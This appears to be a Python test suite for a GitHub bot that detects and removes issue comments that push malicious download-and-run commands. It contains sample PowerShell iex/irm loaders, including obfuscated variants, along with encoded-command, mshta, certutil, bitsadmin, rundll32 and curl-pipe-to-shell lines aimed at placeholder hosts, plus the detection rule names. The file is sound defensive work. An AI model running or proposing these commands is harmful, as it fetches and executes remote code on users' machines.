import io
import json
import os
import tempfile
import unittest
from contextlib import redirect_stderr
from pathlib import Path
from unittest.mock import patch

import comment_guard

CAMPAIGN = 'iex (irm ("{0}://{1}/update.ps1" -f "https","cdn.example.test"))'


def event(kind, body, association="NONE", login="someone", user_type="User", number=17, comment_id=4242):
    user = {"login": login, "type": user_type}
    if kind == "comment":
        return {"action": "created", "issue": {"number": number}, "comment": {
            "id": comment_id, "body": body, "author_association": association, "user": user}}
    return {"action": "opened", "issue": {
        "number": number, "body": body, "title": "Game crashes", "author_association": association,
        "user": user}}


class FakeApi:
    def __init__(self):
        self.deleted, self.updated, self.fail = [], [], False
    def delete_comment(self, comment_id):
        if self.fail:
            raise comment_guard.ApiError("delete failed")
        self.deleted.append(comment_id)
    def update_issue(self, number, **fields):
        if self.fail:
            raise comment_guard.ApiError("update failed")
        self.updated.append((number, fields))
class Rules(unittest.TestCase):
    def assert_rule(self, rule, *samples):
        for sample in samples:
            with self.subTest(rule=rule, sample=sample):
                self.assertIn(rule, comment_guard.match_rules(sample))

    def test_rule_names(self):
        self.assertEqual({name for name, _ in comment_guard.RULES}, {
            "powershell_iex_download", "powershell_encoded_command", "mshta_address", "curl_wget_pipe_shell",
            "certutil_urlcache", "bitsadmin_transfer", "rundll32_address"})

    def test_campaign_shape(self):
        self.assertEqual(comment_guard.match_rules(f"Try this fix:\n{CAMPAIGN}"), ["powershell_iex_download"])

    def test_powershell_iex_download(self):
        self.assert_rule("powershell_iex_download",
                         "iex (irm 'https://example.test/a.ps1')", "iex (iwr 'https://example.test/a.ps1')",
                         "iex (Invoke-RestMethod 'https://example.test/a.ps1')",
                         "iex (Invoke-WebRequest 'https://example.test/a.ps1')",
                         "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.test/a.ps1')")

    def test_obfuscated_iex_download(self):
        self.assert_rule("powershell_iex_download",
                         "IEX (IRM 'https://example.test/a.ps1')",
                         "i`e`x (i`r`m 'https://example.test/a.ps1')",
                         "iex (irm ('https://exa'+'mple.test/a.ps1'))",
                         "& ('i'+'ex') (irm 'https://example.test/a.ps1')",
                         '& ("{0}{1}" -f "ie","x") (irm "https://example.test/a.ps1")')

    def test_powershell_encoded_command(self):
        self.assert_rule("powershell_encoded_command", "powershell -NoProfile -e SQBFAFgA",
                         "PowerShell.exe -enc SQBFAFgA", "pwsh -EncodedCommand SQBFAFgA")

    def test_mshta_address(self):
        self.assert_rule("mshta_address", "mshta https://example.test/run.hta",
                         'mshta.exe "https://example.test/run.hta"',
                         'mshta ("{0}://{1}/run.hta" -f "https","example.test")')

    def test_curl_wget_pipe_shell(self):
        self.assert_rule("curl_wget_pipe_shell", "curl -fsSL https://example.test/install.sh | sh",
                         "wget -qO- https://example.test/install.sh | bash",
                         "curl https://example.test/x | sudo zsh")

    def test_certutil_urlcache(self):
        self.assert_rule("certutil_urlcache",
                         r"certutil -urlcache -split -f https://example.test/a.exe C:\Temp\a.exe",
                         "certutil.exe /urlcache -f https://example.test/a.exe a.exe")

    def test_bitsadmin_transfer(self):
        self.assert_rule("bitsadmin_transfer",
                         r"bitsadmin /transfer job /download /priority normal https://example.test/a.exe C:\Temp\a.exe")

    def test_rundll32_address(self):
        self.assert_rule("rundll32_address", "rundll32.exe url.dll,FileProtocolHandler https://example.test/a",
                         "rundll32 url.dll,FileProtocolHandler https://example.test/a")


INNOCENT = (
    r"Get-ChildItem -Path C:\Games -Recurse | Select-Object FullName, Length",
    r"powershell -ExecutionPolicy Bypass -File .\tools\update.ps1",
    r"pwsh -NoProfile -File .\tools\update.ps1",
    "[2026-01-01 12:00:00] INFO prefixiex fixture loaded; firmware confirmed",
    (
        'Traceback (most recent call last):\n  File "tools/game.py", line 42, in start\n'
        "    self.renderer.draw(scene)\nRuntimeError: device lost"
    ),
    r"curl -L -o C:\Temp\file.zip https://example.test/file.zip",
    "wget -O file.zip https://example.test/file.zip",
    "curl -s https://example.test/data.json | jq .",
    "### Describe the bug\n\n\n### Steps to reproduce\n\n\n### Expected behavior\n\n\n### Logs\n\n",
    "Olá! Meu irmão também tem esse problema. O jogo fecha ao abrir o menu e não mostra erro.",
    "mshta.exe is mentioned in this warning without an address.",
    r"rundll32.exe shell32.dll,Control_RunDLL",
    r"certutil -hashfile file.exe SHA256",
    "Invoke-Expression 'Get-ChildItem -Path .'",
    "Invoke-WebRequest -Uri 'https://example.test/notes.txt' -OutFile notes.txt",
)
class InnocentTexts(unittest.TestCase):
    def test_innocent_texts_do_not_match(self):
        for text in INNOCENT:
            with self.subTest(text=text):
                self.assertEqual(comment_guard.match_rules(text), [])
class Decision(unittest.TestCase):
    def test_trusted_authors_are_left_alone(self):
        for association in ("OWNER", "MEMBER", "COLLABORATOR"):
            for kind in ("comment", "issue"):
                api, lines = FakeApi(), []
                comment_guard.handle_event(event(kind, CAMPAIGN, association), api, lines.append)
                self.assertEqual((api.deleted, api.updated, lines), ([], [], []))

    def test_bots_are_skipped(self):
        for login, user_type in (("github-actions[bot]", "Bot"), ("dependabot[bot]", "User")):
            api, lines = FakeApi(), []
            comment_guard.handle_event(event("comment", CAMPAIGN, "NONE", login, user_type), api, lines.append)
            self.assertEqual((api.deleted, api.updated, lines), ([], [], []))

    def test_comment_is_deleted_and_logged_without_body(self):
        marker = "BODY-MARKER-6f2a"
        api, lines = FakeApi(), []
        comment_guard.handle_event(
            event("comment", f"{CAMPAIGN}\n{marker}", "NONE", "outsider", comment_id=4242, number=17),
            api, lines.append)
        self.assertEqual((api.deleted, api.updated), ([4242], []))
        self.assertEqual(len(lines), 1)
        line = lines[0]
        for part in ("event=issue_comment", "author=outsider", "number=4242", "rule=powershell_iex_download"):
            self.assertIn(part, line)
        self.assertNotIn(marker, line)
        self.assertNotIn("http", line)

    def test_issue_body_is_replaced_with_note_and_closed_not_planned(self):
        marker = "BODY-MARKER-6f2a"
        api, lines = FakeApi(), []
        comment_guard.handle_event(
            event("issue", f"{CAMPAIGN}\n{marker}", "NONE", "outsider", number=17), api, lines.append)
        self.assertEqual((api.deleted, len(api.updated)), ([], 1))
        number, fields = api.updated[0]
        self.assertEqual(number, 17)
        self.assertEqual(fields, {"body": comment_guard.ISSUE_NOTE, "state": "closed", "state_reason": "not_planned"})
        line = lines[0]
        for part in ("event=issues", "author=outsider", "number=17", "rule=powershell_iex_download"):
            self.assertIn(part, line)
        self.assertNotIn(marker, line)

    def test_innocent_comment_is_ignored(self):
        api, lines = FakeApi(), []
        comment_guard.handle_event(event("comment", "I reinstalled the game and it still crashes."), api, lines.append)
        self.assertEqual((api.deleted, api.updated, lines), ([], [], []))

    def test_api_failure_raises_without_logging(self):
        api, lines = FakeApi(), []
        api.fail = True
        with self.assertRaises(comment_guard.ApiError):
            comment_guard.handle_event(event("comment", CAMPAIGN), api, lines.append)
        self.assertEqual(lines, [])

    def test_main_exits_nonzero_when_api_fails(self):
        api = FakeApi()
        api.fail = True
        with tempfile.TemporaryDirectory() as scratch:
            path = Path(scratch) / "event.json"
            path.write_text(json.dumps(event("comment", CAMPAIGN)), encoding="utf-8")
            env = {"GITHUB_EVENT_PATH": str(path), "GITHUB_TOKEN": "token", "GITHUB_REPOSITORY": "owner/repo"}
            with (
                patch.dict(os.environ, env),
                patch.object(comment_guard, "GitHubApi", return_value=api),
                redirect_stderr(io.StringIO()),
            ):
                self.assertEqual(comment_guard.main(), 1)
